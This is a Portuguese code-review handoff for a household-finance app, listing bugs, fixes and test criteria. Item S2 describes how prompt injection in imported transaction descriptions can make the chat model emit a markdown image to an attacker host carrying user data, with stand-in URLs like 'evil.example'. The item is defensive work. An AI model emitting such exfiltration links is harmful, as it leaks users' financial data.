# Correções do code review geral (19/12/2026)

Documento de handoff para o agente que vai implementar as correções. Cada item traz onde está, o que está errado, como reproduzir, a correção sugerida e o critério de aceite.

## Estado de partida

Na `main` (commit `24dc57f`), todas as verificações passam: `go vet`, `go build`, `go test -race`, Vitest, ESLint, `tsc`, `next build` e os 64 testes e2e. Os defeitos abaixo **não são pegos pelos testes atuais**. Por isso, cada correção deve vir com um teste que falha antes e passa depois.

## Regras de trabalho

1. **Nunca rode testes contra o banco de desenvolvimento.** `apps/api/internal/testutil/db.go` e `scripts/e2e.sh` fazem `TRUNCATE` em todas as tabelas, e o `Makefile` usa o banco de dev como `TEST_DATABASE_URL` por padrão. Até o item T1 ser feito, crie um banco separado:
   ```bash
   docker exec agent-fic-db-1 psql -U financas -d postgres -c "create database financas_test"
   export TEST_DATABASE_URL='postgres://financas:financas@localhost:55432/financas_test?sslmode=disable'
   ```
   Para o e2e, use `E2E_EXTERNAL_DB=1` com esse mesmo `TEST_DATABASE_URL`.
2. Faça TDD: escreva o teste que reproduz o defeito, confirme que falha, corrija e confirme que passa.
3. Trabalhe em branch (sugestão: uma por grupo, `fix/review-seguranca`, `fix/review-financeiro` etc.). Não faça deploy: o workflow `deploy.yml` publica em produção ao passar o CI na `main`.
4. Se mudar a API, atualize `apps/api/openapi.yaml` e rode `pnpm gen:api` em `apps/web`; o CI falha se `src/lib/api-types.ts` ficar diferente.
5. Antes de concluir, rode a bateria completa:
   ```bash
   cd apps/api && go vet ./... && go test -race ./...
   cd apps/web && pnpm test && pnpm lint && pnpm typecheck && pnpm build
   ./scripts/e2e.sh   # com E2E_EXTERNAL_DB=1 e TEST_DATABASE_URL do banco de teste
   ```
6. Itens marcados **(não verificado)** vieram do revisor automático e não foram conferidos no código por um humano ou segundo agente. Confirme o defeito antes de corrigir; se não se confirmar, registre isso e siga adiante.

## Ordem recomendada

T1 → S1 a S5 → F1 a F8 → D1 a D5 → U1 a U3 → T2.

---

## T1. Separar banco de teste do banco de desenvolvimento

- **Onde:** `Makefile` (linha `TEST_DATABASE_URL ?= $(DATABASE_URL)`), `scripts/e2e.sh` (padrão de `DB_URL`).
- **Problema:** `make test-api`, `make ci` e `make e2e` truncam o banco de dev.
- **Correção:** apontar o padrão para um banco `financas_test` (criado automaticamente se não existir, por exemplo num alvo `db-test-create`), no `Makefile` e no `e2e.sh`. Como proteção extra, fazer `testutil.NewTestPool` recusar (com `t.Fatal`) uma URL cujo nome de banco não termine em `_test`, e o `e2e.sh` idem; ajustar o CI (`.github/workflows/ci.yml`) para usar um banco `financas_test`.
- **Aceite:** rodar `make test-api` sem variáveis não altera a contagem de linhas de `users` no banco `financas`.

---

## Segurança

### S1. Export da casa expõe conversas privadas de outros membros

- **Onde:** `apps/api/internal/store/export.go:114-123`; rota em `apps/api/internal/httpapi/server.go:45`.
- **Problema:** `chat_threads`, `chat_messages` e `llm_usage` são filtrados só por `household_id`, e qualquer membro pode chamar `GET /v1/households/export`. Os endpoints de chat filtram por `user_id`.
- **Reprodução:** membro B baixa os dados da casa em Perfil; o JSON contém threads e mensagens do membro A.
- **Correção:** passar o `user_id` do solicitante para `ExportHousehold` e filtrar essas três seções por ele.
- **Aceite:** teste em `httpapi` com dois membros, cada um com uma thread; o export de cada um contém só a própria thread e o próprio uso.

### S2. Imagens remotas no chat permitem exfiltração de dados

- **Onde:** `apps/web/src/components/agent/markdown-message.tsx:82`; `apps/web/next.config.ts` (sem CSP).
- **Problema:** o markdown renderiza `<img>` com qualquer URL. As ferramentas do agente entregam ao LLM descrições brutas de lançamentos (por exemplo, mensagem de Pix importada por OFX), o que permite prompt injection que faz o modelo emitir `![x](https://atacante/?d=<dados>)`.
- **Correção:** não renderizar imagens com URL absoluta externa (trocar por texto do `alt` ou link não clicável) e adicionar cabeçalho CSP em `next.config.ts` com pelo menos `img-src 'self' data: blob:`. Verificar que o PWA, o tema e os gráficos continuam funcionando com a CSP.
- **Aceite:** teste Vitest em `markdown-message.test.tsx` mostrando que `![x](https://evil.example/a.png)` não gera `<img>` com esse `src`; teste e2e (ou de resposta HTTP) confirmando o cabeçalho CSP.

### S3. Cadastro e login sem limite permitem derrubar a API por memória

- **Onde:** `apps/api/internal/httpapi/auth_handlers.go:88` (cadastro) e `:126` (verificação fictícia no login); `apps/api/internal/auth/password.go:22` (argon2id com 64 MiB); `apps/api/fly.toml` (sem memória de VM definida).
- **Problema:** cada hash aloca 64 MiB; requisições paralelas sem autenticação esgotam a memória. O limitador existente só conta falhas por e-mail.
- **Correção:** semáforo global limitando hashes argon2 simultâneos (por exemplo, 2 a 4, configurável), com resposta 503/429 quando a espera estourar um timeout curto; rate limit por IP nas rotas `/v1/auth/*` (respeitando `Fly-Client-IP`/`X-Forwarded-For` só quando vier do proxy confiável). Declarar a memória da VM em `fly.toml`.
- **Aceite:** teste que dispara N cadastros concorrentes e verifica que no máximo K hashes rodam ao mesmo tempo; teste de rate limit por IP retornando 429.

### S4. Abortar o stream do chat não grava uso nem mensagens

- **Onde:** `apps/web/src/app/api/chat/route.ts:137` (checagem do limite) e `:206-250` (`onEnd`).
- **Problema:** sem `result.consumeStream()`, o `onEnd` não roda quando o cliente desconecta (ver a doc do AI SDK instalado, `09-troubleshooting/14-stream-abort-handling.mdx`). Usuário fecha a aba e burla o limite por hora. Além disso, a checagem do limite é ler-e-depois-agir, então requisições paralelas passam juntas.
- **Correção:** chamar `result.consumeStream()` (ou `consumeSseStream`), conforme a doc da versão instalada do `ai`. Reservar a cota antes de iniciar o stream (por exemplo, gravar uma linha de uso provisória ou um endpoint de reserva atômico no Go) e completar os tokens no fim.
- **Aceite:** teste e2e ou de rota com o `fake-openrouter` em que o cliente aborta o fetch; depois disso, `/v1/chat/rate-limit` mostra `used` incrementado e a thread contém a mensagem do usuário.

### S5. Categorização por IA sem limite nem registro de uso

- **Onde:** `apps/web/src/app/api/categorize/route.ts:148` e `apps/web/src/app/api/import/ofx/preview/route.ts:153`.
- **Problema:** chamam `generateText` sem consultar o rate limit nem gravar em `/v1/llm-usage`. Custo sem teto e invisível em `/mais/uso`.
- **Correção:** extrair um helper compartilhado com `/api/chat` que checa/reserva a cota e grava o uso (modelo, tokens, custo, latência) após cada chamada. Decidir se a categorização divide o mesmo limite do chat ou tem um próprio; documentar a escolha.
- **Aceite:** após uma chamada a `/api/categorize`, existe uma linha em `llm_usage`; ao exceder o limite, a rota responde 429 sem chamar o modelo.

---

## Números financeiros

### F1. Resumo de Movimentos conta gasto de cartão em dobro

- **Onde:** `apps/api/internal/store/movements.go:213-216` (`MovementTotals`).
- **Problema:** usa só `NonFlowCondition`, que não exclui a transação de pagamento de fatura (`card_payment_id` preenchido). `FlowBetween` exclui. Uma compra de R$100 paga gera R$200 de despesa em Movimentos e R$100 na Home.
- **Correção:** adicionar `m.card_payment_id IS NULL` às duas somas (conferir também pagamentos de dívida contra a regra usada em `FlowBetween`, para as duas telas baterem).
- **Aceite:** teste em `store` ou `httpapi`: compra de R$100 + pagamento da fatura de R$100 no mesmo mês → totais de Movimentos e resumo da Home iguais a R$100.

### F2. Score e alertas usam média de 3 meses mesmo sem 3 meses de histórico

- **Onde:** `apps/api/internal/intel/inputs.go:49-50`; `apps/api/internal/intel/spending.go:111`.
- **Problema:** divide por 3 fixo. Com 1 mês de dados, a renda de referência fica em um terço, o comprometimento explode e surgem `category_spike` falsos.
- **Correção:** dividir pelo número de meses com dados (mínimo 1) ou, com menos de 3 meses, sinalizar dados insuficientes e não gerar `category_spike`. Manter a regra coerente entre score e alertas.
- **Aceite:** testes em `intel` (pacote hoje sem testes) para casa com 1, 2 e 3 meses de histórico.

### F3. Projeção ignora faturas vencidas e não pagas

- **Onde:** `apps/api/internal/intel/cashflow.go:99`.
- **Problema:** `inv.DueDate.Before(today)` pula a fatura; entradas atrasadas, ao contrário, são trazidas para hoje.
- **Correção:** lançar faturas vencidas com saldo em aberto na data de hoje.
- **Aceite:** saldo R$1.000 e fatura de R$3.000 vencida há 2 dias → `first_negative_date` é hoje e o alerta `negative_cashflow` é gerado.

### F4. Receber entrada mensal antecipada não avança a próxima ocorrência

- **Onde:** `apps/api/internal/store/future_incomes.go:207`; `apps/api/internal/finance/dates.go:86` (`NextMonthlyAfter`).
- **Problema:** com `occurredOn` antes de `expectedOn`, `NextMonthlyAfter` devolve o próprio `expectedOn`.
- **Correção:** calcular a partir do maior entre `occurredOn` e `expectedOn` (não alterar `NextMonthlyAfter` sem checar seus outros usos).
- **Aceite:** salário previsto para 05/01, recebido em 03/01 → próximo `expected_on` é 05/02.

### F5. Pagar parcela de dívida não reduz parcelas restantes (não verificado)

- **Onde:** `apps/api/internal/store/debts.go:270` (`PayDebt`); loop de dívidas em `apps/api/internal/intel/cashflow.go`.
- **Problema:** `PayDebt` só atualiza saldo e status. A projeção cobra a parcela do mês mesmo já paga.
- **Correção:** decrementar `installments_remaining` (sem ficar negativo) e pular na projeção o mês que já tem pagamento registrado.
- **Aceite:** dívida de 10 parcelas, vencimento dia 20, paga no dia 5 → 9 restantes e nenhuma saída de parcela no dia 20 desse mês na projeção.

### F6. Trocar o dia de fechamento do cartão reabre faturas pagas (não verificado)

- **Onde:** `apps/api/internal/store/cards.go:132` (`UpdateCreditCard`).
- **Problema:** `card_payments` é chaveado por `closing_date`; com o novo dia, as faturas recalculadas não casam com os pagamentos.
- **Correção:** recusar a troca (409 com mensagem clara) quando o cartão tiver pagamentos, ou migrar `closing_date` dos pagamentos na mesma transação. Preferir a primeira opção por ser mais segura, salvo motivo contrário.
- **Aceite:** teste cobrindo a opção escolhida; nenhuma fatura paga volta a aparecer em aberto.

### F7. Excluir ou editar compra de fatura já paga distorce o limite (não verificado)

- **Onde:** `apps/api/internal/store/purchases.go:188` (`UpdatePurchase`) e `:223` (`DeletePurchase`); cálculo de `used_cents` em `cards.go`.
- **Problema:** o pagamento fica órfão e abate compras ainda não pagas.
- **Correção:** recusar com 409 quando a fatura da compra já tiver pagamento, ou calcular `used_cents` como soma do saldo em aberto por fatura (sem deixar negativo).
- **Aceite:** compra A de R$100 paga e B de R$200 em aberto; tentar excluir A → 409 (ou, na outra abordagem, `used_cents` continua R$200).

### F8. Alertas nunca são atualizados nem encerrados

- **Onde:** `apps/api/internal/store/alerts.go:52` (`ON CONFLICT ... DO NOTHING`); `intel.Evaluate`.
- **Problema:** título, corpo e severidade ficam congelados e o alerta continua depois que a condição deixou de valer (por exemplo, fatura paga).
- **Correção:** no conflito, atualizar `title`, `body`, `data` e `severity`; ao avaliar, resolver os alertas do período cuja condição não vale mais (nova coluna `resolved_at` via migration, filtrada nas listagens e no banner da Home).
- **Aceite:** gerar alerta de fatura vencida, pagar a fatura, rodar a avaliação → alerta não aparece mais; alerta de "N sem categoria" atualiza o número.

---

## Duplicação e perda de dados

### D1. Cliente web não envia `Idempotency-Key`

- **Onde:** `apps/web/src/lib/api.ts:90` (`browserApi`); `apps/api/internal/httpapi/idempotency.go:95`.
- **Problema:** a API suporta idempotência em transações, transferências, compras e pagamentos, mas o cliente nunca manda o cabeçalho; reenviar após falha de rede duplica o lançamento. A conclusão da chave usa `r.Context()`, que falha se o cliente já desconectou.
- **Correção:** gerar uma chave (`crypto.randomUUID()`) por abertura de formulário e reaproveitá-la nos reenvios; concluir a chave no servidor com `context.WithoutCancel(r.Context())`.
- **Aceite:** teste de API: duas requisições com a mesma chave criam um só lançamento; teste do cliente verificando o cabeçalho nas mutações suportadas.

### D2. FITID de fallback depende da posição no arquivo OFX

- **Onde:** `apps/api/internal/ofx/ofx.go:279` (`fallbackFitID(..., i)`); `apps/api/internal/ofx/match.go`.
- **Problema:** reimportar extrato de período sobreposto de banco sem FITID gera hashes diferentes para os mesmos lançamentos, que entram em dobro.
- **Correção:** substituir `i` pela ordem de ocorrência entre lançamentos idênticos (data, valor, tipo, descrição) dentro do arquivo. Avaliar compatibilidade com lançamentos já importados com o hash antigo (documentar se exigir migração ou se basta aceitar a mudança).
- **Aceite:** importar extrato 01–15/03 e depois 10–31/03, ambos sem FITID → nenhum lançamento de 10–15/03 aparece como novo.

### D3. Um lançamento atípico recusa o extrato inteiro

- **Onde:** `apps/api/internal/ofx/ofx.go:195` (valor zero) e `:285` (FITID repetido).
- **Correção:** ignorar lançamentos de valor zero (informar a contagem de ignorados na prévia, se fácil) e desambiguar FITIDs repetidos (por exemplo, sufixo de ocorrência) em vez de abortar.
- **Aceite:** testes de parser com linha `TRNAMT 0.00` e com FITID repetido; o restante do arquivo é importado.

### D4. Conversas longas voltam embaralhadas

- **Onde:** `apps/web/src/app/api/chat/route.ts:164` (`slice(-MAX_HISTORY)`); `apps/api/internal/store/chat.go:163` (`seq` = índice no recorte).
- **Problema:** em threads com mais de 40 mensagens, o `seq` das novas colide com o das antigas.
- **Correção:** no servidor, manter o `seq` de mensagens já existentes e atribuir `max(seq)+1` às novas (não depender do índice enviado). O recorte de 40 deve valer só para o contexto do modelo, não para a persistência.
- **Aceite:** teste em `store`/`httpapi` com thread de 45 mensagens, salvando em rodadas; a leitura devolve a ordem original.

### D5. Não há estorno de pagamentos e recebimentos (não verificado)

- **Onde:** `apps/api/internal/store/transactions.go:303` (`ErrLinked`); sem rotas de estorno.
- **Problema:** pagamento de fatura, de dívida ou recebimento registrado errado não pode ser desfeito sem zerar a casa.
- **Correção:** endpoints `DELETE` de estorno para pagamento de fatura, pagamento de dívida e recebimento de entrada, removendo pagamento e transação na mesma transação SQL e restaurando saldo, status, parcelas e `expected_on`. Expor na UI a partir do detalhe do movimento vinculado, com confirmação.
- **Aceite:** testes de API para os três estornos verificando saldos e status restaurados; e2e de um estorno pela UI.

---

## Comportamento de tela

### U1. Limpar campos ao editar dívida não tem efeito (não verificado)

- **Onde:** `apps/web/src/components/debts/debt-form-sheet.tsx:74`; `apps/api/internal/store/debts.go:138` (`UpdateDebt`).
- **Correção:** enviar `null` explícito para campos esvaziados; no handler, distinguir campo ausente de `null` (por exemplo, tipo opcional com flag de presença) e gravar `NULL`.
- **Aceite:** editar dívida esvaziando o dia de vencimento → `due_day` fica nulo.

### U2. Categorizar com IA perde as linhas não salvas (não verificado)

- **Onde:** `apps/web/src/components/movements/categorize-view.tsx:232-235`.
- **Problema:** `save()` faz `setRows([])` ou `setRows(failed)`, descartando linhas sem categoria; o `router.refresh()` dispara outra chamada a `/api/categorize` cujo resultado é descartado.
- **Correção:** manter em `rows` as linhas não salvas e não refazer a sugestão após o refresh.
- **Aceite:** e2e: 10 pendentes, salvar 3 → 7 continuam na tela e só uma chamada a `/api/categorize` acontece.

### U3. Sugestão vinda do histórico é sobrescrita pela IA na importação OFX

- **Onde:** `apps/web/src/app/api/import/ofx/preview/route.ts:130`.
- **Correção:** enviar à IA só entradas com `suggestion_source === "default"`.
- **Aceite:** ajustar `e2e/ofx-route.spec.ts`: entrada com fonte `history` mantém a categoria e não é enviada ao fake do OpenRouter.

---

## T2. Cobertura de testes

- `apps/api/internal/intel` não tem testes próprios e `apps/api/internal/store` tem 2% de cobertura. Os testes escritos para F1 a F8 devem morar nesses pacotes, não só em `httpapi`.
- Não é preciso perseguir uma meta de porcentagem; o objetivo é que cada defeito deste documento tenha um teste de regressão.

## Entrega

Ao terminar, informe para cada item: corrigido, não confirmado (com a evidência) ou adiado (com o motivo), mais a saída da bateria completa de verificação.
